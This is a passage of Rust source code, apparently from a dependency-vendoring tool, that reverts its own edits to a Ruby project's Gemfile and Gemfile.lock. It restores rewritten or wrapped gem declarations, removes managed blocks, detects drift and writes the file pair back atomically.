    fn lock_refusal(&self, original: &[String], new: &[String]) -> Option<&'static str> {
        let plain = |lines: &[String]| lines.iter().all(|l| is_one_line(l, false));
        let our_section = new.split_last().is_some_and(|(dep, path)| {
            path.first().is_some_and(|l| l == "PATH")
                && path
                    .get(1)
                    .and_then(|l| l.strip_prefix("  remote: "))
                    .is_some_and(|remote| self.is_copy(remote))
                && dep_entry_name(dep) == Some(self.name.as_str())
        });
        if !plain(new) || !our_section {
            return Some(
                "replaces lock lines that are not this patch's own PATH section and dependency \
                 entry",
            );
        }
        let own = |line: &String| {
            if let Some(entry) = at_indent(line, 4) {
                crate::formats::gem::parse_spec(entry).is_some_and(|spec| spec.name == self.name)
            } else if let Some(dependency) = line.strip_prefix("      ") {
                dependency
                    .split([' ', '('])
                    .next()
                    .is_some_and(is_plain_gem_token)
            } else {
                line.starts_with("  remote: ") || dep_entry_name(line) == Some(self.name.as_str())
            }
        };
        (!plain(original) || !original.iter().all(own)).then_some(
            "puts back lock lines that are not this gem's own spec block, source remote and \
             dependency entry",
        )
    }

    /// Whether `line` is the gem's own `CHECKSUMS` entry.
    fn is_checksum(&self, line: &str) -> bool {
        is_one_line(line, false) && checksum_entry(line).is_some_and(|(gem, _)| gem == self.name)
    }
}

const NOT_OUR_DECLARATION: &str =
    "replaces Gemfile text that is not this patch's own `path:` declaration";
const NOT_OUR_CHECKSUM: &str = "swaps CHECKSUMS lines that are not this gem's own entry";

/// A recorded line: no line break or other control character (a tab
/// aside), so it stays the one line it is spliced in as. `cr` allows the
/// CR of a CRLF Gemfile line, which is recorded with it.
fn is_one_line(line: &str, cr: bool) -> bool {
    let body = if cr {
        line.strip_suffix('\r').unwrap_or(line)
    } else {
        line
    };
    !body.chars().any(|c| c.is_control() && c != '\t')
}

/// The keyword options of a declaration's tail, as the vendored rewrite
/// keeps them ([`split_kept_tail`]).
fn kept_keywords(rest: &str) -> String {
    let opts = gemfile::trailing_options(rest.strip_suffix('\r').unwrap_or(rest));
    split_kept_tail(&opts).keywords.to_string()
}

/// The keyword options a vendored declaration carries after its own
/// `path:`: the ones the rewrite kept from the line it replaced.
fn keywords_after_path(rest: &str) -> String {
    let kept = kept_keywords(rest);
    gemfile::split_args(&kept)
        .and_then(|args| args.get(1).map(|(at, _)| kept[*at..].trim().to_string()))
        .unwrap_or_default()
}

// ── revert helpers ───────────────────────────────────────────────────────────

/// What restoring one wiring record found on disk.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RecordRevert {
    /// Restored (or would be, on a dry run) — or already in its reverted
    /// state (convergence: silent per the LIVENESS CONTRACT on
    /// [`RevertOutcome::drift_skipped`]).
    Done,
    /// What vendor wrote is gone and the pre-vendor original is not back
    /// either: genuine third-party drift, left alone in full.
    Drifted,
    /// The wired file itself no longer exists: nothing can still route
    /// through the vendored copy via it.
    FileMissing,
}

/// The Gemfile and Gemfile.lock as one revert sees them: read on first
/// use, edited in memory, and written back only by
/// [`RevertFiles::write_changed`], which [`revert_gem_opts`] skips when any
/// record drifted. So a revert never leaves the lock restored while the
/// Gemfile still names the `path:` copy, or the other way round.
struct RevertFiles<'a> {
    root: &'a Path,
    lock_name: &'static str,
    manifest_name: &'static str,
    // The other pair can still need the artifact after these edits.
    residual: Option<String>,
    lock: Option<RevertFile>,
    gemfile: Option<RevertFile>,
}

struct RevertFile {
    /// `None`: the file does not exist.
    text: Option<String>,
    /// The bytes as read, to put back if a later write fails.
    read: Option<String>,
    /// The line ending `text` is written back in: a CRLF lock is reverted
    /// in LF form, like [`edit_lock`] edits it (#1808).
    eol: LineEndings,
    changed: bool,
}

impl<'a> RevertFiles<'a> {
    fn new(root: &'a Path) -> Self {
        Self {
            root,
            lock_name: GEMFILE_LOCK,
            manifest_name: GEMFILE,
            residual: None,
            lock: None,
            gemfile: None,
        }
    }

    // Ledger records name the original pair even after a project moves it.
    async fn for_entry(
        root: &'a Path,
        name: &str,
        archive: bool,
        references: impl Fn(&str) -> bool,
    ) -> Result<Self, String> {
        use crate::crawlers::ruby_crawler::bundler_loaded_manifest_in;
        use crate::formats::gem::manifest::{twin_manifest_refusal, LoadedManifest};
        use crate::vendor::lock_inventory::ProjectView;

        let mut original = Self::new(root);
        let mut moved = Self {
            lock_name: "gems.locked",
            manifest_name: "gems.rb",
            ..Self::new(root)
        };
        // A configured custom Bundler file can still use the copy even
        // in a project with no gems.rb. Only a Bazel archive ignores it.
        let moved_ref = moved.reference(&references, None).await;
        if archive && moved.absent() {
            return Ok(original);
        }
        let original_ref = original.reference(&references, None).await;
        // Even after a hand restore the selected lock can still have a
        // bare CHECKSUMS line to put back. Honor its selection below.
        let loaded = if archive {
            // Bazel reads the hub labels regardless of BUNDLE_GEMFILE.
            // If the original pair was moved away, only the renamed pair
            // can be unwired, even if the old labels are now stale.
            if original.absent() {
                moved.lock_name
            } else {
                bazel::archive_lock(root).await?
            }
        } else {
            let view = ProjectView::Disk(root);
            let choice = bundler_loaded_manifest_in(&view).await;
            let refuse = |why: String| {
                format!("Cannot select the Bundler files to revert for {name}. {why}")
            };
            let twin = view.is_file(moved.manifest_name);
            if choice == LoadedManifest::Default {
                // Only a uniquely wired, readable pair can be inferred.
                // The other pair still participates in the keep decision,
                // including unreadable files and direct compatibility links.
                match (&original_ref, &moved_ref) {
                    (Ok(Some(_)), Ok(Some(_))) => return Err(refuse(twin_manifest_refusal())),
                    (Ok(Some(_)), _) => original.lock_name,
                    (_, Ok(Some(_))) => moved.lock_name,
                    (Ok(None), Ok(None)) if moved.absent() => original.lock_name,
                    (Ok(None), Ok(None))
                        if original.absent() || (twin && !view.is_file(original.manifest_name)) =>
                    {
                        moved.lock_name
                    }
                    (Ok(None), Ok(None)) => original.lock_name,
                    _ if twin && view.is_file(original.manifest_name) => {
                        return Err(refuse(twin_manifest_refusal()));
                    }
                    _ if twin => moved.lock_name,
                    _ => original.lock_name,
                }
            } else {
                choice
                    .pair(twin)
                    .ok_or_else(|| refuse(choice.unsupported_detail().unwrap_or_default()))?
                    .1
            }
        };
        let (mut active, active_ref, mut inactive, inactive_ref) = if loaded == moved.lock_name {
            (moved, moved_ref, original, original_ref)
        } else {
            (original, original_ref, moved, moved_ref)
        };
        // A deleted partner cannot route through the copy. Restore the
        // surviving file and report FileMissing as for the original pair.
        // A link or unreadable file must still stop the entire edit.
        if active_ref?.is_some() {
            active.text(GEMFILE).await?;
            active.text(GEMFILE_LOCK).await?;
        }
        // A compatibility link directly to a restored file has no
        // independent content. All other unreadable paths remain a keep.
        let inactive_ref = match inactive_ref {
            Err(_) => inactive.reference(&references, Some(&active)).await,
            known => known,
        };
        active.residual = match inactive_ref {
            Ok(Some(file)) => Some(format!("{file} still names the vendored copy of {name}")),
            Err(why) => Some(format!(
                "could not check the other Bundler pair for references to {name}: {why}"
            )),
            Ok(None) => None,
        };
        Ok(active)
    }

    /// Both files were read and absent. A failed or incomplete probe
    /// cannot establish this.
    fn absent(&self) -> bool {
        [&self.gemfile, &self.lock]
            .iter()
            .all(|file| file.as_ref().is_some_and(|file| file.text.is_none()))
    }

    async fn reference(
        &mut self,
        references: &impl Fn(&str) -> bool,
        restored: Option<&Self>,
    ) -> Result<Option<&'static str>, String> {
        for (key, physical) in [
            (GEMFILE, self.manifest_name),
            (GEMFILE_LOCK, self.lock_name),
        ] {
            match self.text(key).await {
                Ok(Some(file)) if references(file.text()) => return Ok(Some(physical)),
                Ok(_) => {}
                Err(why) => {
                    let Some(pair) = restored else {
                        return Err(why);
                    };
                    let expected = if key == GEMFILE {
                        pair.manifest_name
                    } else {
                        pair.lock_name
                    };
                    // Compare only the link itself. Never follow it, resolve a
                    // chain or replace a link in the pair being edited.
                    match tokio::fs::read_link(self.root.join(physical)).await {
                        Ok(target) if self.root.join(&target) == self.root.join(expected) => {}
                        Ok(_) => {
                            return Err(format!(
                                "{physical} is a symbolic link. Its target was not checked"
                            ))
                        }
                        Err(_) => return Err(why),
                    }
                }
            }
        }
        Ok(None)
    }

    async fn finish(
        &self,
        mut outcome: RevertOutcome,
        dir: &str,
        opts: RevertOpts,
    ) -> RevertOutcome {
        if let Some(why) = &self.residual {
            if !opts.keep_artifact && !outcome.drift_skipped() {
                let action = if opts.dry_run { "would keep" } else { "kept" };
                outcome.warnings.push(VendorWarning::new(
                    super::RESIDUAL_REFERENCE_CODE,
                    format!("{action} {dir}: {why}"),
                ));
                if !opts.dry_run {
                    outcome.kept_artifact = true;
                    outcome.warnings.push(VendorWarning::new("vendor_artifact_kept",
                        format!("kept {dir}: check both Bundler pairs, remove any remaining reference to this copy and rerun the revert")));
                }
                return outcome;
            }
        }
        revert::finish(outcome, self.root, dir, opts, KeepPolicy::OnDrift).await
    }

    /// The text of `name` (`GEMFILE` or `GEMFILE_LOCK`), reading it on
    /// first use; `Ok(None)` when it does not exist.
    async fn text(&mut self, name: &str) -> Result<Option<&mut RevertFile>, String> {
        let root = self.root;
        let (physical, slot) = if name == GEMFILE {
            (self.manifest_name, &mut self.gemfile)
        } else {
            (self.lock_name, &mut self.lock)
        };
        if slot.is_none() {
            // Atomic replacement would detach the link from its target.
            if crate::utils::fs::is_symlink(&root.join(physical)).await {
                return Err(crate::hosted::engine::symlink_refusal(physical).message);
            }
            let text = match read_regular_to_string(&root.join(physical)).await {
                Ok(t) => Some(t),
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
                Err(e) => return Err(format!("unreadable {physical}: {e}")),
            };
            let read = text.clone();
            let (eol, text) = match text {
                Some(t) if name == GEMFILE_LOCK => {
                    let (eol, t) = lock_lf_form(t);
                    (eol, Some(t))
                }
                other => (LineEndings::Lf, other),
            };
            *slot = Some(RevertFile {
                read,
                text,
                eol,
                changed: false,
            });
        }
        let file = slot.as_mut().expect("just filled");
        Ok(file.text.is_some().then_some(file))
    }

    /// Write every edited file, lock first. When the Gemfile write fails
    /// after the lock was written, the lock's bytes as read are put back so
    /// the pair is not left half reverted.
    async fn write_changed(&self) -> Result<(), String> {
        let mut written: Option<(&str, &str)> = None;
        for (name, file) in [
            (self.lock_name, &self.lock),
            (self.manifest_name, &self.gemfile),
        ] {
            let Some(RevertFile {
                text: Some(text),
                read,
                eol,
                changed: true,
            }) = file
            else {
                continue;
            };
            let text = eol.restore(text);
            if let Err(e) =
                atomic_write_bytes_preserving_mode(&self.root.join(name), text.as_bytes()).await
            {
                if let Some((prev, bytes)) = written {
                    let _ =
                        atomic_write_bytes_preserving_mode(&self.root.join(prev), bytes.as_bytes())
                            .await;
                }
                return Err(format!("failed to write {name}: {e}"));
            }
            if let Some(read) = read {
                written = Some((name, read));
            }
        }
        Ok(())
    }
}

impl RevertFile {
    fn text(&self) -> &str {
        self.text.as_deref().unwrap_or_default()
    }

    fn set(&mut self, text: String) {
        self.text = Some(text);
        self.changed = true;
    }
}

/// Restore one `gemfile_line` record.
async fn revert_gemfile_record(
    files: &mut RevertFiles<'_>,
    w: &WiringRecord,
    own: &OwnGem<'_>,
) -> Result<RecordRevert, String> {
    let Some(file) = files.text(GEMFILE).await? else {
        return Ok(RecordRevert::FileMissing);
    };
    let text = file.text();
    let Some(written) = w.new.as_ref().and_then(Value::as_str) else {
        return Ok(RecordRevert::Drifted);
    };
    let restored = match w.action {
        WiringAction::Rewritten => {
            let Some(original) = w.original.as_ref().and_then(Value::as_str) else {
                // A MANAGED BLOCK RECORDED AS A LINE (#2903): releases up
                // to 5.2 recorded a patch update over a block a formatter
                // had wrapped as the block's first line, rewritten. The
                // gem had no declaration before the block, so there is no
                // original to carry forward, and the block goes whole as
                // an `Added` one does. Anywhere but between the fences the
                // line was the project's own, and stays.
                let body = written.strip_suffix('\r').unwrap_or(written);
                let block = (is_one_line(body, false) && own.vendored_declaration(body).is_some())
                    .then(|| edited_managed_block(text, own))
                    .flatten();
                let Some(block) = block else {
                    return Ok(RecordRevert::Drifted);
                };
                let restored = format!("{}{}", &text[..block.start], &text[block.end..]);
                file.set(restored);
                return Ok(RecordRevert::Done);
            };
            let mut lines: Vec<&str> = text.split('\n').collect();
            // The recorded line is looked for among the lines Ruby runs,
            // whatever it holds: the ledger is not trusted to record a
            // `gem` call, and a match is what gets it refused below.
            let is_text = text_lines(text);
            // WIRED AS TEXT: a release before #2582 rewrote the line where
            // it stood, which was not code. Still restored.
            // A wired line that ends in a comma is the first line of a
            // wrapped declaration (a patch update repoints that line where
            // it stands and records it): the statement is restored whole
            // below (#2782), not this one line over its continuation.
            let wired = find_wired_gemfile_line(&lines, &is_text, written)
                .filter(|i| !ends_in_comma(lines[*i]))
                .or_else(|| wired_text_line(text, &lines, &is_text, written, own));
            let (at, line) = match wired {
                Some(i) => {
                    if let Some(why) = own.rewrite_refusal(written, original) {
                        return Err(own.refused(w, why));
                    }
                    (i..=i, restore_gemfile_line(lines[i], written, original))
                }
                None => match restore_edited_gemfile_line(text, written, original, own) {
                    // STILL WIRED, EDITED (#2338): restored around the
                    // user's edit.
                    Some(restored) => restored,
                    None => {
                        // ALREADY CONVERGED: the pre-vendor line is back (a
                        // hand restore, a `bundle update` regeneration, an
                        // earlier partial revert) — not drift, nothing to
                        // write. Either line ending: a re-checkout may have
                        // changed it. The line standing as text is not the
                        // declaration back (#2582).
                        let original = original.strip_suffix('\r').unwrap_or(original);
                        let is_back = |(l, is_text): (&&str, &bool)| {
                            !*is_text && l.strip_suffix('\r').unwrap_or(l) == original
                        };
                        if lines.iter().zip(&is_text).any(is_back) {
                            return Ok(RecordRevert::Done);
                        }
                        return Ok(gemfile_left_without_our_line(text, written));
                    }
                },
            };
            lines.splice(at, [line.as_str()]);
            lines.join("\n")
        }
        WiringAction::Added => {
            // A re-checkout may have changed the block's line endings since
            // vendor wrote it (`core.autocrlf`): look for it as written, then
            // as the file now spells its lines.
            let mut written = std::borrow::Cow::Borrowed(written);
            let mut found = text.find(&*written);
            if found.is_none() {
                written = line_endings::respell(&written, line_endings::terminator(text)).into();
                found = text.find(&*written);
            }
            let block = match found {
                Some(at) => at..at + written.len(),
                // STILL WIRED, EDITED (#2338): the block goes with the
                // user's edit of its line.
                None => match own
                    .block_refusal(&written)
                    .is_none()
                    .then(|| edited_managed_block(text, own))
                    .flatten()
                {
                    Some(block) => block,
                    // ALREADY CONVERGED: an Added block's reverted state is
                    // its absence (the LIVENESS CONTRACT's "key is absent"
                    // case) — unless an edited copy of it still wires the
                    // gem in.
                    None => return Ok(gemfile_left_without_our_line(text, &written)),
                },
            };
            if let Some(why) = own.block_refusal(&written) {
                return Err(own.refused(w, why));
            }
            let mut out = String::with_capacity(text.len());
            out.push_str(&text[..block.start]);
            out.push_str(&text[block.end..]);
            out
        }
    };
    file.set(restored);
    Ok(RecordRevert::Done)
}

/// The index of the Gemfile line carrying the `written` wiring: the exact
/// line, or else the one line whose code matches it and whose trailing
/// comment the user added, edited or removed (#988). A line whose code
/// changed too (an option added, the line reformatted) is not matched:
/// restoring the original over it would silently drop the user's edit.
/// `None` when no line, or more than one, matches. A line that is text
/// is not looked at (`is_text`, from [`text_lines`]).
fn find_wired_gemfile_line(lines: &[&str], is_text: &[bool], written: &str) -> Option<usize> {
    let mut code_lines = lines.iter().enumerate().filter(|(i, _)| !is_text[*i]);
    if let Some((i, _)) = code_lines.clone().find(|(_, l)| **l == written) {
        return Some(i);
    }
    let code = split_line_comment(written).0.trim_end();
    let mut hits = code_lines
        .by_ref()
        .filter(|(_, l)| split_line_comment(l).0.trim_end() == code);
    let (i, _) = hits.next()?;
    hits.next().is_none().then_some(i)
}

/// The index of the Gemfile line that holds the `written` wiring as text:
/// inside a `=begin` block, a heredoc body or the `__END__` section.
/// Releases before #2582 took such a line for the gem's declaration and
/// rewrote it, and gave the lock the gem's `PATH` section. The revert
/// still undoes that pair, or the project would be left with a lock
/// nothing here can restore. `None` when the line is not there exactly
/// once as written, or when a line of code names the gem: that one is
/// the declaration, and the text is the user's.
fn wired_text_line(
    text: &str,
    lines: &[&str],
    is_text: &[bool],
    written: &str,
    own: &OwnGem<'_>,
) -> Option<usize> {
    let is_gem_call = gem_call_lines(text);
    let names_gem = |(i, l): (usize, &&str)| {
        let trimmed = l.trim_start();
        is_gem_call[i]
            && match gem_declaration_any(trimmed) {
                Some(decl) => decl.name == own.name,
                None => gem_call_mentions_name(trimmed, &own.name),
            }
    };
    if lines.iter().enumerate().any(names_gem) {
        return None;
    }
    let mut hits = lines
        .iter()
        .enumerate()
        .filter(|(i, l)| is_text[*i] && **l == written);
    let (i, _) = hits.next()?;
    hits.next().is_none().then_some(i)
}

/// The wired declaration of `own`'s gem on a Gemfile line whose code the
/// user edited (#2338), read argument by argument: the one quoted pin of
/// the vendored version, the one `path:` to this patch's copy, and keyword
/// options around them. `None` for a line that is anything else: another
/// pin or a second constraint, a positional argument, a statement modifier,
/// a second statement, a parenthesized call.
struct EditedWiredLine<'l> {
    /// The line up to the end of the gem's name: its indentation and
    /// `gem "<name>"` as the user spells them.
    head: &'l str,
    /// The quote the user's line names the gem with.
    quote: char,
    /// The options beside `path:`, in the line's order, each trimmed.
    keywords: Vec<&'l str>,
}

impl OwnGem<'_> {
    fn edited_wired_line<'l>(&self, line: &'l str) -> Option<EditedWiredLine<'l>> {
        let body = line.strip_suffix('\r').unwrap_or(line);
        let decl = self.vendored_declaration(body.trim_start())?;
        if !is_one_line(body, false) || gem_line_tail_blocks_edit(decl.rest).is_some() {
            return None;
        }
        let args = gemfile::split_args(gemfile::code_of(decl.rest)?)?;
        // The tail opens with the comma after the name.
        let (first, args) = args.split_first()?;
        if !first.1.trim().is_empty() {
            return None;
        }
        let (mut pins, mut paths, mut keywords) = (0, 0, Vec::new());
        for (i, (_, arg)) in args.iter().enumerate() {
            let arg = arg.trim();
            // A bare string is a version constraint: the pin vendor wrote,
            // first, and no other. A string with more behind it is the key
            // of an option (`"require" => false`).
            if let Some((_, value, "")) = quoted_literal(arg) {
                let value = value.trim();
                let pinned = value.strip_prefix('=').map_or(value, str::trim_start);
                if i != 0 || pinned != self.version {
                    return None;
                }
                pins += 1;
            } else if let Some(value) = arg.strip_prefix("path:") {
                let (_, path, after) = quoted_literal(value.trim_start())?;
                if !after.is_empty() || !self.is_copy(path) {
                    return None;
                }
                paths += 1;
            } else if is_keyword_arg(arg) || outside_strings(arg, "=>") {
                keywords.push(arg);
            } else {
                return None;
            }
        }
        (pins == 1 && paths == 1).then(|| EditedWiredLine {
            head: &body[..body.len() - decl.rest.len()],
            quote: decl.quote,
            keywords,
        })
    }

    /// The Gemfile's one line that declares the gem, or that names it in
    /// a `gem` call the line grammar cannot read as another gem's
    /// declaration: its index among the lines of the Gemfile `text`, split
    /// at `\n`, and the line. `None` when there is no such line, or more
    /// than one. A line that is not code ([`gem_call_lines`]) is neither.
    fn sole_declaration<'l>(&self, text: &'l str) -> Option<(usize, &'l str)> {
        let mut declared = text
            .split('\n')
            .zip(gem_call_lines(text))
            .enumerate()
            .filter(|(_, (l, is_code))| {
                let trimmed = l.trim_start();
                *is_code
                    && match gem_declaration_any(trimmed) {
                        Some(decl) => decl.name == self.name,
                        None => gem_call_mentions_name(trimmed, &self.name),
                    }
            });
        let (i, (line, _)) = declared.next()?;
        declared.next().is_none().then_some((i, line))
    }

    /// [`Self::sole_declaration`] as the one statement it is (#2782): the
    /// lines a formatter wrapped it over (`rubocop -a` breaks a line of
    /// more than 120 characters after a comma) read as one. A line of the
    /// statement that ends in a comma continues on the next, which is
    /// joined on behind one space. `None` as well where the wrapped
    /// statement is not plain arguments line after line: a comment behind
    /// one of those commas, a comma inside a string or a bracket the line
    /// leaves open (joining there would change the value), a blank line, a
    /// comment line or text ([`text_lines`]) where the next argument
    /// should stand, or no line left to end it. A break anywhere else
    /// (behind `=>`, behind an opening bracket) is not joined, so the
    /// first line is read alone and [`Self::edited_wired_line`] refuses
    /// it.
    fn sole_statement<'l>(&self, text: &'l str) -> Option<LiveDeclaration<'l>> {
        let (first, line) = self.sole_declaration(text)?;
        statement_from(text, first, line)
    }
}

/// The statement that starts on line `first` of the Gemfile `text` (split
/// at `\n`), which is `line`: that line, or the lines a formatter wrapped
/// the statement over, joined ([`OwnGem::sole_statement`] has the rules).
fn statement_from<'l>(text: &'l str, first: usize, line: &'l str) -> Option<LiveDeclaration<'l>> {
    // The comment behind a line's trailing comma, where it has one.
    fn continues(line: &str) -> Option<&str> {
        let (code, comment) = split_line_comment(line);
        code.trim_end().ends_with(',').then_some(comment)
    }
    // Whether the line closes every string and bracket it opens, so
    // that its trailing comma stands between two arguments.
    fn balanced(line: &str) -> bool {
        let body = line.strip_suffix('\r').unwrap_or(line);
        gemfile::code_of(body).is_some_and(|code| gemfile::split_args(code).is_some())
    }
    if continues(line).is_none() {
        return Some(LiveDeclaration {
            lines: first..=first,
            line: line.into(),
        });
    }
    let lines: Vec<&str> = text.split('\n').collect();
    let is_text = text_lines(text);
    let body = |at: usize| lines[at].strip_suffix('\r').unwrap_or(lines[at]);
    let mut joined = String::new();
    let mut last = first;
    while let Some(comment) = continues(lines[last]) {
        let next = lines.get(last + 1)?.trim();
        if !comment.is_empty()
            || !balanced(lines[last])
            || next.is_empty()
            || next.starts_with('#')
            || is_text[last + 1]
        {
            return None;
        }
        joined.push_str(if last == first {
            body(last).trim_end()
        } else {
            body(last).trim()
        });
        joined.push(' ');
        last += 1;
    }
    joined.push_str(body(last).trim());
    // The joined line ends as the file's lines do.
    if line.ends_with('\r') {
        joined.push('\r');
    }
    Some(LiveDeclaration {
        lines: first..=last,
        line: joined.into(),
    })
}

/// The Gemfile's one declaration of a gem ([`OwnGem::sole_statement`]).
struct LiveDeclaration<'l> {
    /// The indexes of the lines it stands on, among the Gemfile's lines
    /// split at `\n`: one, or every line of a wrapped statement.
    lines: std::ops::RangeInclusive<usize>,
    /// The statement on one line, a wrapped one joined.
    line: std::borrow::Cow<'l, str>,
}

/// Whether `code` holds `pat` outside its string literals.
fn outside_strings(code: &str, pat: &str) -> bool {
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for (i, c) in code.char_indices() {
        match quote {
            Some(_) if escaped => escaped = false,
            Some(_) if c == '\\' => escaped = true,
            Some(q) if c == q => quote = None,
            Some(_) => {}
            None if c == '"' || c == '\'' => quote = Some(c),
            None if code[i..].starts_with(pat) => return true,
            None => {}
        }
    }
    false
}

/// The Gemfile's one declaration of `own`'s gem, when the user edited the
/// code of the line vendor wrote and it still wires the gem to this
/// patch's copy at the vendored version (#2338): the indexes of its lines
/// in the Gemfile, more than one where a formatter wrapped it (#2782), and
/// the one line to put there. Vendor reads such a line as wired, and so do
/// `vendor --check` and bundler, so the revert does as well, and undoes
/// only what vendor did:
///
/// - the pin goes back to the `original` line's version constraints;
/// - the `path:` option comes off;
/// - every other option is the user's line's, so one they added stays and
///   one they took off stays off, as do the line's indentation (a move
///   into a `group`, `platforms` or conditional block) and its quotes;
/// - the comment follows [`restore_gemfile_line`]: the original's, unless
///   the user changed the one vendor wrote.
///
/// `None`, which leaves the line to the drift rule, when the gem is
/// declared more than once, when the line is not one
/// [`EditedWiredLine`], when it now sits in a block that picks its gems'
/// source (`source`, `git`, `github`, `path`: restored there, the gem
/// would resolve from a source the restored lock does not name), or when
/// the restored line would not be a plain declaration vendor could have
/// rewritten.
fn restore_edited_gemfile_line(
    text: &str,
    written: &str,
    original: &str,
    own: &OwnGem<'_>,
) -> Option<(std::ops::RangeInclusive<usize>, String)> {
    let statement = own.sole_statement(text)?;
    let live: &str = &statement.line;
    // The ledger's lines are held to the rule of an unedited restore. A
    // recorded line that ends in a comma is the first line of a wrapped
    // declaration, which a patch update records alone (#2782): the
    // options vendor kept are on continuation lines the ledger does not
    // hold.
    let recorded_wrapped = ends_in_comma(written);
    let refusal = if recorded_wrapped {
        own.wrapped_rewrite_refusal(written, original)
    } else {
        own.rewrite_refusal(written, original)
    };
    if refusal.is_some() {
        return None;
    }
    let edited = own.edited_wired_line(live)?;
    let line_start: usize = text
        .split('\n')
        .take(*statement.lines.start())
        .map(|l| l.len() + 1)
        .sum();
    if crate::formats::gem::ruby::block_stack(text, line_start)
        .iter()
        .any(|frame| frame.source.is_some())
    {
        return None;
    }

    // The original's version constraints: its code up to the keyword
    // options the vendored line carried over, less a `;` that ends the
    // statement. Anything else behind a `;` is not this declaration's.
    let original_body = original.strip_suffix('\r').unwrap_or(original);
    let original_decl = gem_declaration(original_body, &own.name)?;
    let original_head = &original_body[..original_body.len() - original_decl.rest.len()];
    let original_code = split_line_comment(original_decl.rest).0.trim_end();
    let original_code = original_code
        .strip_suffix(';')
        .map_or(original_code, str::trim_end);
    if outside_strings(original_code, ";") {
        return None;
    }
    let kept = kept_keywords(original_decl.rest);
    let constraints = if kept.is_empty() {
        original_code
    } else {
        original_code
            .strip_suffix(kept.as_str())?
            .trim_end()
            .strip_suffix(',')?
            .trim_end()
    };

    // The head is the user's. One vendor's rewrite left as it wrote it
    // (`gem "<name>"`) goes back to the original's spelling, behind the
    // line's indentation; one in other quotes takes the constraints along,
    // when they are plain strings that read the same in either.
    let written_body = written.strip_suffix('\r').unwrap_or(written);
    let written_decl = gem_declaration(written_body, &own.name)?;
    let written_head = &written_body[..written_body.len() - written_decl.rest.len()];
    let indent = &edited.head[..edited.head.len() - edited.head.trim_start().len()];
    let mut line = if edited.head.trim_start() == written_head {
        format!("{indent}{original_head}{constraints}")
    } else if edited.quote != original_decl.quote
        && !constraints.contains([edited.quote, '\\', '#'])
    {
        let constraints = constraints.replace(original_decl.quote, &edited.quote.to_string());
        format!("{}{constraints}", edited.head)
    } else {
        format!("{}{constraints}", edited.head)
    };
    for keyword in &edited.keywords {
        line.push_str(", ");
        line.push_str(keyword);
    }
    let (live_code, live_comment) = split_line_comment(live);
    // The comment vendor wrote. Behind a wrapped statement the ledger does
    // not hold it, so it is read off the original as the rewrite does
    // ([`split_kept_tail`]): the comment rides along with the tail the
    // rewrite keeps, and one that trails quoted constraints alone goes.
    let kept_tail = gemfile::trailing_options(original_decl.rest);
    let written_comment = if recorded_wrapped {
        split_kept_tail(&kept_tail).comment
    } else {
        split_line_comment(written).1
    };
    if live_comment.trim() == written_comment.trim() {
        line.push_str(&original_body[split_line_comment(original).0.trim_end().len()..]);
    } else {
        let live_body = live.strip_suffix('\r').unwrap_or(live);
        line.push_str(live_body[live_code.trim_end().len()..].trim_end());
    }

    // What goes back is a declaration vendor could rewrite again: one
    // plain call, no source option, nothing computed.
    let restored = gem_declaration(line.trim_start(), &own.name)?;
    if restored.paren || rest_blocks_edit(restored.rest).is_some() {
        return None;
    }
    let ends_cr = if live.ends_with('\r') == written.ends_with('\r') {
        original.ends_with('\r')
    } else {
        live.ends_with('\r')
    };
    if ends_cr {
        line.push('\r');
    }
    Some((statement.lines, line))
}

/// The byte range of `own`'s managed block in the Gemfile `text`, when the
/// user edited the declaration between its fences (#2338): the two fence
/// lines around the Gemfile's one declaration of the gem, which still
/// wires it to this patch's copy at the vendored version
/// ([`EditedWiredLine`]), on one line or wrapped over several (#2782).
/// The block is vendor's own text and the gem had no declaration before
/// it, so the whole of it goes, the user's option or comment on the
/// declaration included. `None` leaves the block to the drift rule.
fn edited_managed_block(text: &str, own: &OwnGem<'_>) -> Option<std::ops::Range<usize>> {
    let lines: Vec<&str> = text.split('\n').collect();
    let statement = own.sole_statement(text)?;
    own.edited_wired_line(&statement.line)?;
    let (first, last) = (*statement.lines.start(), *statement.lines.end());
    let fence = |at: Option<usize>, want: &str| {
        at.and_then(|at| lines.get(at))
            .is_some_and(|l| l.strip_suffix('\r').unwrap_or(l) == want)
    };
    if !fence(first.checked_sub(1), MANAGED_OPEN) || !fence(Some(last + 1), MANAGED_CLOSE) {
        return None;
    }
    let start: usize = lines[..first - 1].iter().map(|l| l.len() + 1).sum();
    let len: usize = lines[first - 1..=last + 1]
        .iter()
        .map(|l| l.len() + 1)
        .sum();
    Some(start..(start + len).min(text.len()))
}

/// What a Gemfile whose recorded wiring (`written`: the rewritten line or
/// the managed block) is no longer found verbatim means for the revert.
/// Vendor reads a Gemfile that still contains the copy path as wired, so
/// revert does too: such a Gemfile, or one that now points the gem at
/// another source, is drift and keeps the lock wired as well. A Gemfile
/// that declares the gem from the registry again (or not at all) has
/// converged, so the lock can follow it back.
fn gemfile_left_without_our_line(text: &str, written: &str) -> RecordRevert {
    let Some((name, copy)) = written.split('\n').find_map(|l| {
        let d = gem_declaration_any(l)?;
        Some((d.name, gem_line_path_value(d.rest)?))
    }) else {
        return RecordRevert::Drifted;
    };
    // A wrapped declaration is read with the lines it continues on
    // (#2782): the option that repoints it can stand on any of them.
    let lines: Vec<&str> = text.split('\n').collect();
    let repointed = lines
        .iter()
        .zip(gem_call_lines(text))
        .enumerate()
        .any(|(i, (l, is_code))| {
            is_code
                && gem_declaration(l.trim_start(), name).is_some_and(|d| {
                    let rest = with_continuation_lines(d.rest, &lines[i + 1..]);
                    gem_line_path_value(&rest).is_some() || gemfile::source_option(&rest).is_some()
                })
        });
    if text.contains(copy) || repointed {
        RecordRevert::Drifted
    } else {
        RecordRevert::Done
    }
}

/// Whether the code of a Gemfile line ends in a comma, so that its
/// statement continues on the next line.
fn ends_in_comma(line: &str) -> bool {
    split_line_comment(line).0.trim_end().ends_with(',')
}

/// The argument tail `rest` of a declaration with the code of the lines it
/// continues on behind it: while the code so far ends in a comma, the next
/// of the `following` lines that is not blank or a comment. A wide reading,
/// for looking a wrapped declaration over for an option; what the unwind
/// rewrites is read by [`OwnGem::sole_statement`].
fn with_continuation_lines<'a>(rest: &'a str, following: &[&str]) -> std::borrow::Cow<'a, str> {
    if !ends_in_comma(rest) {
        return rest.into();
    }
    let mut joined = split_line_comment(rest).0.trim_end().to_string();
    for line in following {
        let code = split_line_comment(line).0.trim();
        if code.is_empty() {
            continue;
        }
        joined.push(' ');
        joined.push_str(code);
